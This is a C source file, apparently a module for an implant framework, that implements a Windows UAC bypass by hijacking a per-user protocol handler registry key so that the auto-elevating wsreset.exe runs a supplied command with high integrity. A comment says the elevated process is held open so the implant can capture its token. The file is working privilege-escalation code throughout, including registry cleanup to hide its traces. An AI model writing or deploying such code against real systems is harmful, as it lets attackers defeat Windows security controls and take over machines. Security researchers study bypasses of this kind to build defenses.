#include "../../module_interface.h"
#include "../shared/elev_helpers.c"
#include <shellapi.h>
#include <shlobj.h>

// UACME #68 — wsreset.exe shell protocol hijack
//
// wsreset.exe auto-elevates and opens ms-gamingoverlay: URI protocol.
// We hijack HKCU\Software\Classes\AppX82a6gwre4fdg3bt635ez5jnsbheda5v\Shell\open\command
// to point to our payload. When wsreset.exe launches, it executes our
// command with high integrity.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "uac_wsreset",
    .description = "UAC bypass via wsreset.exe protocol handler hijack (UACME #68)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    const char* reg_path = "Software\\Classes\\AppX82a6gwre4fdg3bt635ez5jnsbheda5v\\Shell\\open\\command";
    HKEY hKey;

    char cmd_buf[1024];
    DWORD cmd_len;
    if (args && args_len > 0) {
        cmd_len = min(args_len, sizeof(cmd_buf) - 1);
        memcpy(cmd_buf, args, cmd_len);
        cmd_buf[cmd_len] = '\0';
    } else {
        // Keep the elevated child alive long enough for the implant to
        // find it in the process snapshot and capture its token.
        _snprintf(cmd_buf, sizeof(cmd_buf),
            "cmd.exe /c \"whoami /groups > \"" ELEV_PROOF_PATH "\" & ping -n 25 127.0.0.1 >nul\"");
        cmd_len = (DWORD)strlen(cmd_buf);
    }

    LONG result = RegCreateKeyExA(HKEY_CURRENT_USER, reg_path, 0, NULL,
                                  REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (result != ERROR_SUCCESS) {
        const char* err = "RegCreateKey failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)cmd_buf, cmd_len + 1);
    RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ, (BYTE*)"", 1);
    RegCloseKey(hKey);

    SHELLEXECUTEINFOA sei = { 0 };
    sei.cbSize = sizeof(sei);
    sei.lpFile = "C:\\Windows\\System32\\wsreset.exe";
    sei.nShow  = SW_HIDE;
    sei.fMask  = SEE_MASK_NOCLOSEPROCESS;

    if (!ShellExecuteExA(&sei) || (UINT_PTR)sei.hInstApp <= 32) {
        RegDeleteTreeA(HKEY_CURRENT_USER,
            "Software\\Classes\\AppX82a6gwre4fdg3bt635ez5jnsbheda5v");
        const char* err = "ShellExecuteEx wsreset failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (args && args_len > 0) {
        WaitForSingleObject(sei.hProcess, 10000);
    } else {
        Sleep(2000);
        elev_wait_and_capture_token("cmd.exe", 20000);
        WaitForSingleObject(sei.hProcess, 30000);
    }
    CloseHandle(sei.hProcess);

    Sleep(2000);
    RegDeleteTreeA(HKEY_CURRENT_USER,
        "Software\\Classes\\AppX82a6gwre4fdg3bt635ez5jnsbheda5v");

    const char* ok = "elevated via wsreset.exe";
    *output_len = (DWORD)strlen(ok);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, ok, *output_len);
    return MOD_SUCCESS;
}
